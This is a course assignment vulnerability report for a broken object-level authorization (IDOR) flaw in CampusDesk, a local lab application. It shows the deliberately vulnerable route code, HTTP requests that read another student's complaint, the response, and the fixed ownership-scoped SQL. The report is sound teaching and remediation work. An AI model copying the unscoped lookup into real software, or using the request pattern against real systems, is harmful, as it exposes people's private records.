# Vulnerability Report: CD-LAB-01 — Broken Object-Level Authorization (BOLA / IDOR)

> **Vulnerability ID:** `CD-LAB-01`  
> **Course / Assessment:** CIA 3 Web Application Security  
> **Target Environment:** CampusDesk Vulnerability Lab (`http://127.0.0.1:4001`)  
> **Affected Route:** `GET /lab/api/complaints/:id`  
> **Severity:** High  
> **CVSS v3.1 Vector:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` (Base Score: 6.5)  
> **OWASP Top 10:** API1:2023 — Broken Object Level Authorization (BOLA)  
> **CWE:** CWE-639: Authorization Bypass Through User-Controlled Key  

---

## 1. Description & Technical Analysis

In CampusDesk, grievance records contain sensitive personal, academic, and disciplinary narratives. `CD-LAB-01` demonstrates Broken Object-Level Authorization where an authenticated user (such as a student) can query and retrieve grievance records belonging to any other student simply by providing the target complaint's UUID in the path parameter.

### Vulnerable Code Pattern (`lab/vulnerable/routes/complaints.ts`)
```ts
router.get('/:id', requireLabAuth, (req: Request, res: Response) => {
  const { id } = req.params;
  // VULNERABLE: Direct lookup without scoping by created_by or department
  const complaint = db.prepare(`SELECT * FROM complaints WHERE id = ?`).get(id);
  res.json({ success: true, complaint });
});
```

---

## 2. Controlled Proof-of-Concept & Reproduction

### Prerequisites
- Lab server running on `http://127.0.0.1:4001` (`CAMPUSDESK_LAB_MODE=true`).
- Authenticated session as synthetic user **Student 2** (`student2@campus.edu`).

### Reproduction Steps
1. Log into the Lab as Student 2:
   ```http
   POST /lab/api/auth/login HTTP/1.1
   Host: 127.0.0.1:4001
   Content-Type: application/json

   {"email":"student2@campus.edu","password":"LabPassword123!"}
   ```
2. Request Student 1's complaint (`11111111-1111-4111-8111-000000000001`):
   ```http
   GET /lab/api/complaints/11111111-1111-4111-8111-000000000001 HTTP/1.1
   Host: 127.0.0.1:4001
   Cookie: campusdesk_lab_session=<STUDENT_2_TOKEN>
   ```

### Observed Vulnerable Result
```json
HTTP/1.1 200 OK
Content-Type: application/json

{
  "success": true,
  "vulnerability": "CD-LAB-01: BOLA/IDOR - Complaint returned regardless of ownership or role",
  "complaint": {
    "id": "11111111-1111-4111-8111-000000000001",
    "ticket_ref": "LAB-2026-0001",
    "created_by": "c1f7b0e1-7c9b-4b2a-8801-000000000001",
    "subject": "Lab A Workstation Memory Fault",
    "description": "Workstation A-14 in Linux Laboratory experiences reproducible memory faults during practical tests.",
    "status": "submitted"
  }
}
```

---

## 3. Security Impact

- **Confidentiality:** High. Unauthorized disclosure of student grievance complaints, academic issues, and personal information to peer students.
- **Enumeration:** While UUIDv4 identifiers cannot be trivially iterated sequentially, attackers can harvest IDs via shared URLs, network logs, or other information leaks.

---

## 4. Remediation & Secure Architecture

In Secure Mode (`apps/api/src/modules/complaints/routes.ts` & `apps/api/src/db/complaintRepo.ts`):
1. Object ownership is strictly checked in the SQL query:
   ```sql
   SELECT * FROM complaints 
   WHERE id = ? AND (created_by = ? OR (department_id = ? AND ? IN ('faculty', 'hod')))
   ```
2. When an unauthorized user requests a foreign complaint UUID, the API returns **HTTP 404 NOT_FOUND** (not 403) to prevent resource existence enumeration.

---

## 5. Evidence Reference

- Screenshot: [lab/evidence/screenshots/lab-02-bola-idor.png](file:///D:/University/8%20sem/web%20application%20security/CIA/WebApp/lab/evidence/screenshots/lab-02-bola-idor.png)
- Automated Test: `lab/tests/lab-vulnerabilities.test.ts` (Test Case: `LAB-01`)
